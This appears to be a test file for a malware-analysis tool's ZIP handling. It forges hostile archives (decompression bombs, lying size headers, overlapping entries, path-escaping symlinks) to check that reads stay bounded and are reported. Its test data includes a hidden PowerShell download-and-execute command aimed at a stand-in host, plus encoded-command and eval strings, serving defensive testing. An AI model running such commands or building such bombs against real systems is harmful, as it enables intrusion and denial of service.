'use strict';
// zip-members.test.js — every member of a ZIP is listed for the contents
// scan, whatever its compression ratio, and what is read of it is bounded
// by what really comes out (src/inner-files.js `fromZip` / `readZipEntry`).
//
// A ratio is no reason to leave a member out: any file can be padded until
// it compresses a hundredfold. The bounds are the per-file cap on the
// bytes that really come out (whatever the header declares), the load's
// archive budget, and the contents scan's own limits; a read that stops
// for one of them says why, on the member's row and, where the row alone
// does not explain it, on the container's findings.
//
// The archives are built here (tests/helpers/zip-damage.js `forge`): the
// sizes their headers declare are whatever each case needs.

const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const zlib = require('node:zlib');
const { loadModules } = require('../helpers/load-bundle.js');
const { forge } = require('../helpers/zip-damage.js');

const ctx = loadModules(
  ['vendor/pako.min.js', 'vendor/jszip.min.js', 'src/constants.js', 'src/file-format.js', 'src/decompressor.js',
    'src/renderers/ole-cfb-parser.js', 'src/vba-project.js', 'src/vba-utils.js', 'src/container-yara.js',
    'src/inner-files.js', 'src/ole-objects.js', 'src/zip-recover.js', 'src/archive-analysis.js', 'src/render-route.js',
    'src/renderer-helpers.js', 'src/tar-parser.js', 'src/renderers/zip-renderer.js', 'src/archive-budget.js', 'src/codecs/codec-budget.js',
    'src/renderers/java-class.js', 'src/renderers/java-behaviour.js', 'src/renderers/jar-renderer.js'],
  { expose: ['InnerFiles', 'OleObjects', 'JSZip', 'PARSER_LIMITS', 'ZipRecover', 'RenderRoute', 'ZipRenderer', 'ContainerYara', 'CodecBudget', 'JarRenderer', 'JavaBehaviour'] });
const { InnerFiles, OleObjects, JSZip, PARSER_LIMITS, ZipRecover, RenderRoute, ZipRenderer, ContainerYara, CodecBudget, JarRenderer, JavaBehaviour } = ctx;

const MiB = 1024 * 1024;
const CAP = PARSER_LIMITS.INNER_MAX_FILE_BYTES;

// Text a hundred times (and more) longer than it deflates to: a line,
// then spaces. `n` bytes in all.
const padded = (line, n) => Buffer.concat([Buffer.from(line), Buffer.alloc(n - line.length, 0x20)]);
const load = (buf) => JSZip.loadAsync(buf);
const said = (f) => Array.from(f.incomplete || [], x => `${x.severity}: ${x.what}`);

test('a member that compresses more than a hundredfold is listed and read whole', async () => {
  const text = padded('see http://example.invalid/payload.hta and powershell -enc SQBFAFgA\n', 2000068);
  const buf = forge([{ name: 'notes.txt', data: text }, { name: 'ok.txt', data: 'ok' }]);
  const zip = await load(buf);
  const e = zip.file('notes.txt');
  assert.ok(e._data.uncompressedSize / e._data.compressedSize > 100, 'the case is past MAX_RATIO');
  const f = {};
  const list = InnerFiles.fromZip(zip, null, { findings: f });
  // Listed after the members that do not, so members that inflate to the
  // contents scan's limits cannot keep it from the rest.
  assert.deepEqual([...list.map(x => x.path)], ['ok.txt', 'notes.txt']);
  // Its size is not known until it is read.
  assert.equal(list[1].size, 0);
  const out = await list[1].read();
  assert.equal(out.length, text.length);
  assert.ok(Buffer.from(out).equals(text));
  assert.deepEqual(said(f), []);
});

test('a member that declares a small size and inflates past the cap stops at the cap, said; the next one reads', async () => {
  // 40 MiB of zeros declared as 1,000 bytes, in both headers.
  const bomb = Buffer.alloc(40 * MiB);
  const buf = forge([
    { name: 'a.bin', data: bomb, cusize: 1000, lusize: 1000 },
    { name: 'b.txt', data: 'after the bomb' },
  ]);
  assert.ok(buf.length < 100 * 1024);
  const zip = await load(buf);
  const f = {};
  const list = InnerFiles.fromZip(zip, null, { findings: f });
  assert.deepEqual([...list.map(x => [x.path, x.size])], [['a.bin', 0], ['b.txt', 0]]);
  const info = {};
  await assert.rejects(InnerFiles.readZipEntry(zip.file('a.bin'), 0, null, info), (e) => e.innerWhy === 'size');
  // It stopped within a deflate block's output of the cap (deflate
  // gives at most ~1,030 bytes per input byte; JSZip feeds 16 KiB).
  assert.ok(info.got > CAP && info.got <= CAP + 17 * MiB, String(info.got));
  await assert.rejects(list[0].read(), (e) => e.innerWhy === 'size');
  assert.deepEqual(said(f), ['medium: a file in the ZIP archive unpacks to more than its header declares, past what Loupe reads of one file']);
  assert.match(f.incomplete[0].why, /^a\.bin: its header declares 1,000 bytes; Loupe stopped after /);
  assert.equal(Buffer.from(await list[1].read()).toString(), 'after the bomb');
});

test('a member whose header declares another size than it unpacks to is read as it unpacks, and said', async () => {
  const script = 'powershell -nop -w hidden -c "iex (New-Object Net.WebClient).DownloadString(\'http://example.invalid/a\')"\n'.repeat(40);
  const buf = forge([
    { name: 'small.ps1', data: script, cusize: 10 },              // declares less
    { name: 'large.txt', data: 'tiny', cusize: 5 * MiB },          // declares more
    // Broken before anything comes out: null (its row: unreadable).
    { name: 'broken.txt', data: 'hello', body: Buffer.from([0x07, 0xff, 0xff, 0xff]) },
  ]);
  const zip = await load(buf);
  const f = {};
  const list = InnerFiles.fromZip(zip, null, { findings: f, label: 'the JAR' });
  // large.txt declares more than 100 times its stored size: listed last.
  assert.deepEqual([...list.map(x => x.path)], ['small.ps1', 'broken.txt', 'large.txt']);
  const a = await list[0].read();
  assert.equal(Buffer.from(a).toString(), script);
  const b = await list[2].read();
  assert.equal(Buffer.from(b).toString(), 'tiny');
  assert.equal(await list[1].read(), null);
  assert.deepEqual(said(f), ['medium: a file in the JAR does not unpack to the size its header declares: its data is damaged or cut short, or its header was changed; Loupe read what came out']);
  assert.match(f.incomplete[0].why, /^small\.ps1: its header declares 10 bytes; it unpacks to 4,200$/);
});

test('the archive budget stops reads: the member is a limit stop, said once on the container', async () => {
  const buf = forge([
    { name: 'a.txt', data: padded('a', 2 * MiB) },
    { name: 'b.txt', data: padded('b', 2 * MiB) },
    { name: 'c.txt', data: padded('c', 2 * MiB) },
  ]);
  const zip = await load(buf);
  let used = 0;
  const cap = 3 * MiB;
  ctx.window = { app: { _archiveBudget: {
    decoded(n) { used += n; return used <= cap; },
    get bytesLeft() { return Math.max(0, cap - used); },
    decodedReason: 'spent',
  } } };
  try {
    const f = {};
    const list = InnerFiles.fromZip(zip, null, { findings: f, label: 'the package' });
    assert.equal((await list[0].read()).length, 2 * MiB);
    await assert.rejects(list[1].read(), (e) => e.innerWhy === 'limit');
    await assert.rejects(list[2].read(), (e) => e.innerWhy === 'limit');
    assert.deepEqual(said(f), ['info: the package was unpacked only in part: the archive budget (bytes of files unpacked for analysis) was spent']);
    assert.match(f.incomplete[0].why, /^b\.txt and any file after it/);
  } finally {
    delete ctx.window;
  }
});

test('past MAX_ENTRIES the listing is cut, and said', async () => {
  const n = PARSER_LIMITS.MAX_ENTRIES + 5;
  const files = [];
  for (let i = 0; i < n; i++) files.push({ name: 'f' + i, data: '', store: true });
  const zip = await load(forge(files));
  const f = {};
  const list = InnerFiles.fromZip(zip, null, { findings: f });
  assert.equal(list.length, PARSER_LIMITS.MAX_ENTRIES);
  assert.deepEqual(said(f), ['info: the ZIP archive lists more files than Loupe reads']);
  assert.match(f.incomplete[0].why, /^10,005 files; the first 10,000 are listed/);
  // With codeFirst the scripts come first, then the cut.
  const g = {};
  files.push({ name: 'run.js', data: 'x', store: true });
  const ordered = InnerFiles.fromZip(await load(forge(files)), null, { findings: g, codeFirst: true });
  assert.equal(ordered.length, PARSER_LIMITS.MAX_ENTRIES);
  assert.equal(ordered[0].path, 'run.js');
  assert.equal(said(g).length, 1);
});

test('readZipEntry: a stream that never ends is paused at the cap, never held whole', async () => {
  // A stand-in for JSZip's stream that gives 1 MiB a tick until paused:
  // a gigabyte if nothing stops it.
  let emitted = 0;
  let paused = false;
  const handlers = {};
  const stream = {
    on(ev, fn) { handlers[ev] = fn; return stream; },
    pause() { paused = true; },
    resume() {
      const tick = () => {
        if (paused || emitted >= 1024) return;
        emitted++;
        handlers.data(new Uint8Array(MiB));
        setImmediate(tick);
      };
      setImmediate(tick);
    },
  };
  const entry = { dir: false, internalStream: () => stream };
  await assert.rejects(InnerFiles.readZipEntry(entry, 8 * MiB), (e) => e.innerWhy === 'size');
  assert.ok(paused);
  assert.equal(emitted, 9);
  // Opening one from a view: the same, at MAX_UNCOMPRESSED.
  emitted = 0; paused = false;
  await assert.rejects(InnerFiles.openZipEntry(entry), (e) => e.innerWhy === 'size');
  assert.equal(emitted, PARSER_LIMITS.MAX_UNCOMPRESSED / MiB + 1);
  // And a member that will not come out says so.
  await assert.rejects(InnerFiles.openZipEntry({ dir: false, internalStream: () => { throw new Error('x'); } }), /damaged/);
});

// ── OOXML embeddings (OleObjects.fromZip) ──────────────────────────────────

test('an OOXML embedding past the cap is named, not dropped in silence, whatever its header declares', async () => {
  const big = OleObjects.MAX_EMBEDDING_BYTES;
  const buf = forge([
    { name: '[Content_Types].xml', data: '<Types/>' },
    // Declares more than the cap (and is small): read like any other.
    { name: 'word/embeddings/oleObject1.bin', data: 'x', cusize: big + 1 },
    // Declares 100 bytes and inflates past the cap: stopped, said.
    { name: 'word/embeddings/oleObject2.bin', data: Buffer.alloc(big + MiB), cusize: 100 },
    // Will not inflate.
    { name: 'word/embeddings/oleObject3.bin', data: 'y', body: Buffer.from([0x07, 0xff]) },
  ]);
  const zip = await load(buf);
  const opened = countReads(zip);
  const objs = await OleObjects.fromZip(zip);
  assert.equal(objs.length, 0);
  assert.ok(opened.includes('word/embeddings/oleObject1.bin'));
  assert.deepEqual(Array.from(objs.notRead, x => [x.name, x.why]), [
    ['word/embeddings/oleObject2.bin', 'size'], ['word/embeddings/oleObject3.bin', 'unreadable'],
  ]);
  const f = { externalRefs: [] };
  OleObjects.apply(f, objs);
  assert.deepEqual(said(f), [
    'info: an embedded object is larger than Loupe reads (32 MiB each, 64 MiB in all)',
    'medium: an embedded object could not be unpacked',
  ]);
});

// ── What a header declares decides nothing ─────────────────────────────────

const ab = (b) => b.buffer.slice(b.byteOffset, b.byteOffset + b.length);
const u8 = (b) => new Uint8Array(b.buffer, b.byteOffset, b.byteLength);
const DROPPER = fs.readFileSync(path.join(__dirname, '..', '..', 'examples', 'windows-scripts', 'wsh-dropper.js'));
// The Zip64 extended-information field holding a size of `n`.
const zip64Size = (n) => { const b = Buffer.alloc(12); b.writeUInt16LE(1, 0); b.writeUInt16LE(8, 2); b.writeBigUInt64LE(BigInt(n), 4); return b; };
// Every JSZip entry's reads, counted.
function countReads(zip) {
  const opened = [];
  for (const [name, e] of Object.entries(zip.files)) {
    const real = e.internalStream.bind(e);
    e.internalStream = (t) => { opened.push(name); return real(t); };
  }
  return opened;
}

// What every JSZip entry's reads inflated, by name and in all.
function countInflated(zip) {
  const seen = { total: 0, by: {} };
  for (const [name, e] of Object.entries(zip.files)) {
    const real = e.internalStream.bind(e);
    e.internalStream = (t) => {
      const st = real(t);
      st.on('data', (c) => { seen.total += c.length; seen.by[name] = (seen.by[name] || 0) + c.length; });
      return st;
    };
  }
  return seen;
}

test('fromZip: a member that declares more than the per-file cap is listed with no size, so the scan reads it', async () => {
  const zip = await load(forge([{ name: 'notes.txt', data: DROPPER, cusize: 40 * MiB, lusize: 40 * MiB }]));
  const list = InnerFiles.fromZip(zip);
  assert.equal(list[0].size, 0);
  assert.equal((await list[0].read()).length, DROPPER.length);
});

test('fromZip with codeFirst: code comes first whatever its ratio; the ratio orders only members of one kind', async () => {
  const png = Buffer.from('89504e470d0a1a0a0000000d49484452', 'hex');
  const files = [{ name: 'manifest.json', data: '{"background":{"service_worker":"bg.js"}}' }];
  for (let i = 0; i < 310; i++) files.push({ name: `img/i${String(i).padStart(3, '0')}.png`, data: png, store: true });
  files.push({ name: 'img/padded.png', data: padded('x', 300 * 1024) });
  files.push({ name: 'bg.js', data: padded('eval(atob(x))\n', 300 * 1024) });
  files.push({ name: 'a.js', data: 'x' });
  const list = InnerFiles.fromZip(await load(forge(files)), null, { codeFirst: true });
  const paths = [...list.map(x => x.path)];
  assert.deepEqual(paths.slice(0, 3), ['a.js', 'bg.js', 'manifest.json']);
  // Among the images, the one past MAX_RATIO comes last.
  assert.equal(paths[paths.length - 1], 'img/padded.png');
  assert.equal(paths.length, 314);
});

test('readZipText: a member read as text stops at its cap, whatever it declares, and says why', async () => {
  const zip = await load(forge([{ name: 'MANIFEST.MF', data: Buffer.alloc(8 * MiB, 0x41), cusize: 100, lusize: 100 },
    { name: 'ok.MF', data: '\ufeffMain-Class: A\n' }]));
  await assert.rejects(InnerFiles.readZipText(zip.file('MANIFEST.MF'), 65536), (e) => e.innerWhy === 'size');
  // As JSZip's async('string') reads it: a byte order mark is kept.
  assert.equal(await InnerFiles.readZipText(zip.file('ok.MF'), 65536), '\ufeffMain-Class: A\n');
  await assert.rejects(InnerFiles.readZipText(null, 10), /would not unpack/);
});

test('ZipRecover: data JSZip reads as an empty file or a folder is a view of its own, rebuilt as the file it is', async () => {
  const cases = [
    ['a size of 0', { name: 'notes.txt', data: DROPPER, cusize: 0, lusize: 0 }, 'notes.txt'],
    ['a Zip64 size of 2^32', { name: 'notes.txt', data: DROPPER, cusize: 0xFFFFFFFF, cextra: zip64Size(2 ** 32), lusize: 0xFFFFFFFF, lextra: zip64Size(2 ** 32) }, 'notes.txt'],
    ['a Zip64 size of 2^40', { name: 'notes.txt', data: DROPPER, cusize: 0xFFFFFFFF, cextra: zip64Size(2 ** 40), lusize: 0xFFFFFFFF, lextra: zip64Size(2 ** 40) }, 'notes.txt'],
    ['stored, a size of 0', { name: 'notes.txt', data: DROPPER, store: true, cusize: 0, lusize: 0 }, 'notes.txt'],
    ['the folder attribute', { name: 'run.js', data: DROPPER, extAttr: 0x10 }, 'run.js'],
    ['a name ending in a slash', { name: 'run.js/', data: DROPPER }, 'run.js'],
  ];
  for (const [what, e, name] of cases) {
    const buf = forge([{ name: 'readme.txt', data: 'hello\n' }, e]);
    // JSZip drops the data.
    const z = await load(buf);
    const listed = InnerFiles.fromZip(z);
    const own = listed.find(x => x.path === name);
    if (own) assert.equal((await own.read()).length, 0, what);
    const r = ZipRecover.read(u8(buf));
    const view = r.views.find(v => v.key === 'hollow');
    assert.ok(view, what);
    assert.equal(view.label, 'files ZIP libraries read as empty or as folders', what);
    assert.ok(r.issues.some(i => i.key === 'hollow' && i.severity === 'medium'), what);
    const built = await load(ZipRecover.build(u8(buf), view.entries));
    const f = built.file(name);
    assert.ok(f && !f.dir, what);
    assert.ok(Buffer.from(await InnerFiles.readZipEntry(f)).equals(DROPPER), what);
    // A member of the analysed file, through RenderRoute.
    const rz = RenderRoute._readZip({}, ab(buf), { id: 'zip', via: 'magic' });
    assert.ok(rz.members.some(m => m.path === '[files ZIP libraries read as empty or as folders]'), what);
  }
});

test('ZipRecover: real folders and empty files are no finding, however their nothing is written', async () => {
  const buf = forge([
    { name: 'dir/', data: '' },                                                // deflated: 03 00
    { name: 'empty.txt', data: '' },
    { name: 'stored/', data: '', store: true },
    { name: 'blocks.txt', data: '', body: Buffer.from([0x01, 0x00, 0x00, 0xff, 0xff]) },  // one empty stored block
    { name: 'attr', data: '', extAttr: 0x10 },
    { name: 'ok.txt', data: 'ok' },
  ]);
  const r = ZipRecover.read(u8(buf));
  assert.equal(r.views.length, 0);
  assert.equal(r.issues.length, 0, JSON.stringify(r.issues));
});

test('ZipRecover hostile: thousands of entries sharing one long stream that yields nothing are looked at once', () => {
  // One local entry whose deflate data is 2 MiB of empty stored blocks,
  // and 5,000 central records naming it, each with a size of 0.
  const blocks = Buffer.concat([Buffer.alloc(0), ...Array.from({ length: 2 * MiB / 5 }, () => Buffer.from([0x00, 0x00, 0x00, 0xff, 0xff])), Buffer.from([0x03, 0x00])]);
  const one = forge([{ name: 'a.txt', data: '', body: blocks }]);
  const local = one.subarray(0, 30 + 5 + blocks.length);
  const recs = [];
  for (let i = 0; i < 5000; i++) {
    const nm = Buffer.from('n' + i + '.txt');
    const r = Buffer.alloc(46);
    r.writeUInt32LE(0x02014b50, 0); r.writeUInt16LE(0x0314, 4); r.writeUInt16LE(20, 6); r.writeUInt16LE(8, 10);
    r.writeUInt32LE(blocks.length, 20); r.writeUInt32LE(0, 24); r.writeUInt16LE(nm.length, 28);
    recs.push(r, nm);
  }
  const cd = Buffer.concat(recs);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(5000, 8); end.writeUInt16LE(5000, 10);
  end.writeUInt32LE(cd.length, 12); end.writeUInt32LE(local.length, 16);
  const buf = Buffer.concat([local, cd, end]);
  const t0 = Date.now();
  const r = ZipRecover.read(u8(buf));
  assert.ok(Date.now() - t0 < 5000, 'took ' + (Date.now() - t0) + ' ms');
  assert.ok(!r.views.some(v => v.key === 'hollow'));
});

test('ZipRecover hostile: thousands of folders with data under one name: the view holds a count of them, renamed, in linear time, and says the rest', async () => {
  // A file JSZip takes for a folder by its attribute keeps its name; the
  // folders with data under the same name take others. All the same size,
  // so the view takes them in file order.
  const files = [{ name: 'a', data: 'x----', store: true, extAttr: 0x10 }];
  for (let i = 0; i < 3000; i++) files.push({ name: 'a/', data: 'x' + String(i).padStart(4, '0'), store: true });
  const buf = forge(files);
  const t0 = Date.now();
  const r = ZipRecover.read(u8(buf));
  const view = r.views.find(v => v.key === 'hollow');
  const count = PARSER_LIMITS.INNER_MAX_FILES;
  assert.equal(view.entries.length, count);
  const built = ZipRecover.build(u8(buf), view.entries);
  assert.ok(Date.now() - t0 < 3000, 'took ' + (Date.now() - t0) + ' ms');
  const z = await load(built);
  const names = Object.keys(z.files).filter(n => !z.files[n].dir);
  assert.equal(names.length, count);
  assert.equal(Buffer.from(await InnerFiles.readZipEntry(z.file('a'))).toString(), 'x----');
  assert.ok(names.includes('a (2)') && names.includes('a (' + count + ')'));
  const row = r.issues.find(x => x.key === 'hollow').text;
  assert.match(row, new RegExp('^3001 files in the archive hold data'));
  assert.match(row, new RegExp('Loupe lists the data of ' + count + ' files among the files inside, as a view of their own; ' + (3001 - count) + ' files were left out of it: ' + (3001 - count) + ' are past the ' + count + ' files the view holds$'));
});

test('a file of the archive named like one of Loupe\'s views does not take its place: the view takes the next free name', async () => {
  const tail = Buffer.concat([DROPPER, Buffer.alloc(1200, 0x20)]);
  const decoy = { name: '[data after the archive]', data: 'decoy\n' };
  const buf = Buffer.concat([forge([decoy, { name: 'readme.txt', data: 'hello\n' }]), tail]);
  const z = RenderRoute._readZip({}, ab(buf), { id: 'zip', via: 'magic' });
  const f = { risk: 'low', externalRefs: [], interestingStrings: [], metadata: {} };
  f._innerFiles = InnerFiles.fromZip(await load(buf));
  RenderRoute._applyZip(f, z, 'zip');
  const paths = [...f._innerFiles.map(x => x.path)];
  assert.deepEqual(paths, ['[data after the archive]', 'readme.txt', '[data after the archive 2]']);
  assert.equal(Buffer.from(await f._innerFiles[0].read()).toString(), 'decoy\n');
  assert.ok(Buffer.from(await f._innerFiles[2].read()).equals(tail));

  // Two copies of one name: the copy JSZip hides is analysed, whatever a
  // file of the archive is called.
  const dup = forge([{ name: 'notes.txt', data: DROPPER }, { name: '[other copies of duplicated names]', data: 'decoy\n' }, { name: 'notes.txt', data: 'fine\n' }]);
  const g = { risk: 'low', externalRefs: [], interestingStrings: [], metadata: {} };
  g._innerFiles = InnerFiles.fromZip(await load(dup));
  RenderRoute._applyZip(g, RenderRoute._readZip({}, ab(dup), { id: 'zip', via: 'magic' }), 'zip');
  const view = g._innerFiles.find(x => x.path === '[other copies of duplicated names 2]');
  assert.ok(view, [...g._innerFiles.map(x => x.path)].join(', '));
  const inside = await load(await view.read());
  assert.ok(Buffer.from(await InnerFiles.readZipEntry(inside.file('notes.txt'))).equals(DROPPER));
});

test('OOXML embeddings: one that unpacks to more than it declares is stopped at its declared size, then tried again under the loop\'s clock', async () => {
  const zeros = Buffer.alloc(40 * MiB);
  const body = zlib.deflateRawSync(zeros);
  const files = [{ name: '[Content_Types].xml', data: '<Types/>' }];
  for (let i = 0; i < 10; i++) files.push({ name: `word/embeddings/oleObject${i}.bin`, data: zeros, body, cusize: 100, lusize: 100 });
  const zip = await load(forge(files));
  const opened = countReads(zip);
  // The test's clock: it runs out once the 13th read has begun.
  const objs = await OleObjects.fromZip(zip, { signal: { get aborted() { return opened.length >= 13; } } });
  assert.equal(objs.length, 0);
  // Each once in the first pass, stopped at its 100 bytes; then up to
  // the cap, two of them, until the clock runs out in the third read.
  assert.equal(opened.length, 13);
  assert.deepEqual(Array.from(objs.notRead, x => x.why), ['size', 'size', 'time', 'time', 'time', 'time', 'time', 'time', 'time', 'time']);

  // Seventy embeddings that are not compound files, each what it says:
  // all read, as the objects found are counted, not the reads.
  const many = [{ name: '[Content_Types].xml', data: '<Types/>' }];
  for (let i = 0; i < 70; i++) many.push({ name: `word/embeddings/o${String(i).padStart(2, '0')}.bin`, data: 'not a compound file' });
  const z2 = await load(forge(many));
  const opened2 = countReads(z2);
  const o2 = await OleObjects.fromZip(z2);
  assert.equal(opened2.length, 70);
  assert.equal(o2.notRead.length, 0);
});

// The real objects of examples/office/ole-objects.docx, behind `front`.
async function oleBehind(front) {
  const real = await load(fs.readFileSync(path.join(__dirname, '..', '..', 'examples', 'office', 'ole-objects.docx')));
  const files = [{ name: '[Content_Types].xml', data: '<Types/>' }].concat(front);
  for (const n of Object.keys(real.files).filter(n => /embeddings\//.test(n)).sort()) {
    files.push({ name: n.replace('oleObject', 'zz-oleObject'), data: Buffer.from(await real.file(n).async('uint8array')) });
  }
  return load(forge(files));
}

test('OOXML embeddings: parts in front of the real objects take nothing from them, whatever they declare or unpack to', async () => {
  // The example holds three objects.
  const want = (objs) => assert.equal(objs.length, 3, JSON.stringify(objs.notRead));
  // Sixty-four tiny parts that are not objects (each read, as on main).
  const tiny = [];
  for (let i = 0; i < 64; i++) tiny.push({ name: `word/embeddings/a${String(i).padStart(3, '0')}.bin`, data: 'x' });
  const a = await OleObjects.fromZip(await oleBehind(tiny));
  want(a);
  assert.equal(a.notRead.length, 0);
  // Two that honestly unpack to 40 MiB: declared past the cap, tried last.
  const zeros = Buffer.alloc(40 * MiB);
  const body = zlib.deflateRawSync(zeros);
  const big = [0, 1].map(i => ({ name: `word/embeddings/a${i}.bin`, data: zeros, body }));
  const b = await OleObjects.fromZip(await oleBehind(big));
  want(b);
  assert.deepEqual(Array.from(b.notRead, x => x.why), ['size', 'size']);
  // Three that declare 100 bytes and unpack to 31 MiB each.
  const z31 = Buffer.alloc(31 * MiB);
  const b31 = zlib.deflateRawSync(z31);
  const lying = [0, 1, 2].map(i => ({ name: `word/embeddings/a${i}.bin`, data: z31, body: b31, cusize: 100, lusize: 100 }));
  const c = await OleObjects.fromZip(await oleBehind(lying));
  want(c);
});

test('OOXML embeddings: one clock for every read, kept or not: overlapping embeddings that each declare just under the cap stop when it runs out, counted, with the reason', { timeout: 60000 }, async () => {
  // Twenty embeddings that declare 32 MiB - 1 and unpack to 33 MiB, in
  // front of the real objects: each first-pass read gives 32 MiB - 1 and
  // is refused. A reader that trusts the header inflates them all.
  const cap = OleObjects.MAX_EMBEDDING_BYTES;
  const z33 = Buffer.alloc(33 * MiB);
  const body = zlib.deflateRawSync(z33);
  const front = [];
  for (let i = 0; i < 20; i++) front.push({ name: `word/embeddings/a${String(i).padStart(2, '0')}.bin`, data: z33, body, cusize: cap - 1, lusize: cap - 1 });
  const zip = await oleBehind(front);
  const inflated = countInflated(zip);
  // The test's clock runs out once 100 MiB have come out, in the fourth read.
  const objs = await OleObjects.fromZip(zip, { signal: { get aborted() { return inflated.total > 100 * MiB; } } });
  // The read in hand stops within a buffer of it.
  assert.ok(inflated.total <= 100 * MiB + MiB, String(inflated.total));
  // Every one of them is named, with the real objects behind them.
  assert.equal(objs.notRead.length, 23);
  const f = { externalRefs: [] };
  OleObjects.apply(f, objs);
  assert.deepEqual(said(f), ['info: 23 embedded objects were not read: reading them took longer than the 2 s Loupe allows, and was stopped']);
  assert.equal(OleObjects.READ_MS, PARSER_LIMITS.PARTS_READ_MS);
  assert.equal(OleObjects.MAX_WORK, undefined);
  // A clock run out before the loop: nothing is read.
  const none = countReads(zip);
  const late = await OleObjects.fromZip(zip, { deadline: Date.now() - 1 });
  assert.deepEqual(none, []);
  assert.ok(late.notRead.every(x => x.why === 'time'));
});

// `n` entries whose data overlap: each entry's deflate stream quotes the
// next entry's local header in a stored block, so it runs on through every
// later entry to the shared `tail` (raw deflate). Each is named `name(i)`
// and declares `declared` bytes.
function overlapped(n, name, tail, declared) {
  const heads = [];
  for (let i = 0; i < n; i++) {
    const nm = Buffer.from(name(i));
    const h = Buffer.alloc(30);
    h.writeUInt32LE(0x04034b50, 0); h.writeUInt16LE(20, 4); h.writeUInt16LE(8, 8);
    h.writeUInt32LE(declared, 22); h.writeUInt16LE(nm.length, 26);
    heads.push(Buffer.concat([h, nm]));
  }
  const stored = (len) => Buffer.from([0, len & 0xFF, len >> 8, ~len & 0xFF, (~len >> 8) & 0xFF]);
  const pieces = [];
  const at = [];
  let off = 0;
  for (let i = 0; i < n; i++) {
    at.push(off);
    const q = i < n - 1 ? stored(heads[i + 1].length) : Buffer.alloc(0);
    pieces.push(heads[i], q);
    off += heads[i].length + q.length;
  }
  pieces.push(tail);
  const end0 = off + tail.length;
  const cds = [];
  for (let i = 0; i < n; i++) {
    const nm = Buffer.from(name(i));
    const csize = end0 - (at[i] + heads[i].length);
    pieces[2 * i].writeUInt32LE(csize, 18);
    const c = Buffer.alloc(46);
    c.writeUInt32LE(0x02014b50, 0); c.writeUInt16LE(20, 4); c.writeUInt16LE(20, 6); c.writeUInt16LE(8, 10);
    c.writeUInt32LE(csize, 20); c.writeUInt32LE(declared, 24); c.writeUInt16LE(nm.length, 28); c.writeUInt32LE(at[i], 42);
    cds.push(Buffer.concat([c, nm]));
  }
  const cd = Buffer.concat(cds);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(n, 8); end.writeUInt16LE(n, 10);
  end.writeUInt32LE(cd.length, 12); end.writeUInt32LE(end0, 16);
  return Buffer.concat([...pieces, cd, end]);
}

test('a read that gives nothing is under the clock too: text parts over a stream of empty blocks stop when it runs out', { timeout: 60000 }, async () => {
  // 200,000 empty stored deflate blocks (1 MB that inflate to nothing),
  // under 60 text parts that each declare more than MAX_PART and give
  // almost nothing: a reader that trusts the header reads none of them.
  const empty = Buffer.concat([Buffer.alloc(200000 * 5).fill(Buffer.from([0, 0, 0, 0xff, 0xff])), Buffer.from([3, 0])]);
  const zip = await load(overlapped(60, i => `p${String(i).padStart(2, '0')}.xml`, empty, ContainerYara.MAX_PART + 1));
  assert.equal(Object.keys(zip.files).length, 60);
  const opened = countReads(zip);
  // The test's clock runs out once the third read has begun: that read
  // gives no output to look at the clock with, so the clock's own look
  // stops it, or it ends; no read begins after it.
  const parts = await ContainerYara.textParts(zip, null, { signal: { get aborted() { return opened.length >= 3; } } });
  assert.equal(opened.length, 3);
  assert.equal(parts.late, true);
  // What they give (the local headers they quote) is kept; the rest are
  // counted.
  assert.ok(parts.length >= 2, String(parts.length));
  assert.equal(parts.length + parts.notRead, 60);
});

test('ZIP symbolic links: a target is read up to 4,096 characters and the read stops there, so every link is read whatever the ones before it inflate', async () => {
  const link = (name, data, extra) => Object.assign({ name, data, extAttr: (0o120755 << 16) >>> 0 }, extra);
  const zeros = Buffer.alloc(40 * MiB);
  const body = zlib.deflateRawSync(zeros);
  const files = [link('a/evil', '../../../etc/passwd')];
  for (let i = 0; i < 12; i++) files.push(link(`b/l${String(i).padStart(2, '0')}`, zeros, { body, cusize: 10, lusize: 10 }));
  files.push(link('c/late', '../../late'));
  const bytes = forge(files);
  const zip = await load(bytes);
  const inflated = countInflated(zip);
  const real = JSZip.loadAsync;
  // analyzeForSecurity loads the bytes itself: hand it this instance.
  JSZip.loadAsync = async () => zip;
  let f;
  try { f = await new ZipRenderer().analyzeForSecurity(ab(bytes), 't.zip'); }
  finally { JSZip.loadAsync = real; }
  // Each of the twelve stopped within a buffer of its cap.
  for (let i = 0; i < 12; i++) {
    const n = inflated.by[`b/l${String(i).padStart(2, '0')}`];
    assert.ok(n > 0 && n <= ZipRenderer.LINK_TARGET_BYTES + 64 * 1024, `b/l${i}: ${n}`);
  }
  const refs = (f.externalRefs || []).map(r => r.url || '').join(' | ');
  assert.match(refs, /escape the archive root: a\/evil/);
  assert.match(refs, /c\/late/);
  assert.ok(!said(f).some(x => /symbolic link/.test(x)), said(f).join(' | '));
});

// ── What a refused read costs (the second fix round) ───────────────────────

test('readZipEntry: a read stops within a buffer of its cap, however much the block of input in hand inflates to', async () => {
  // 16 KiB of deflated zeros inflate to 16 MiB: JSZip hands its inflater
  // that much input at a time.
  const zeros = Buffer.alloc(40 * MiB);
  const zip = await load(forge([{ name: 'a', data: zeros, body: zlib.deflateRawSync(zeros), cusize: 10, lusize: 10 }]));
  for (const cap of [4096, MiB]) {
    const info = {};
    await assert.rejects(InnerFiles.readZipEntry(zip.file('a'), cap, null, info), e => e.innerWhy === 'size');
    // What the inflater still gives after the stop arrives on later ticks.
    await new Promise(r => setTimeout(r, 50));
    assert.ok(info.got > cap && info.got <= cap + 64 * 1024, `cap ${cap}: inflated ${info.got}`);
  }
});

test('a member honestly larger than the per-file cap is too large, not a header that lies; one that declares less is said', async () => {
  const big = Buffer.alloc(CAP + MiB, 0x41);
  const f = {};
  const [honest] = InnerFiles.fromZip(await load(forge([{ name: 'big.dat', data: big }])), null, { findings: f });
  await assert.rejects(honest.read(), e => e.innerWhy === 'size');
  assert.deepEqual(said(f), []);
  const g = {};
  const [lying] = InnerFiles.fromZip(await load(forge([{ name: 'big.dat', data: big, cusize: 1000, lusize: 1000 }])), null, { findings: g });
  await assert.rejects(lying.read(), e => e.innerWhy === 'size');
  assert.equal(said(g).length, 1);
  assert.match(said(g)[0], /^medium: a file in the ZIP archive unpacks to more than its header declares/);
});

// An archive whose central records point where each entry asks (`at`: the
// offset of a local header written inside another entry's data).
function archiveAt(entries) {
  const parts = [];
  const cds = [];
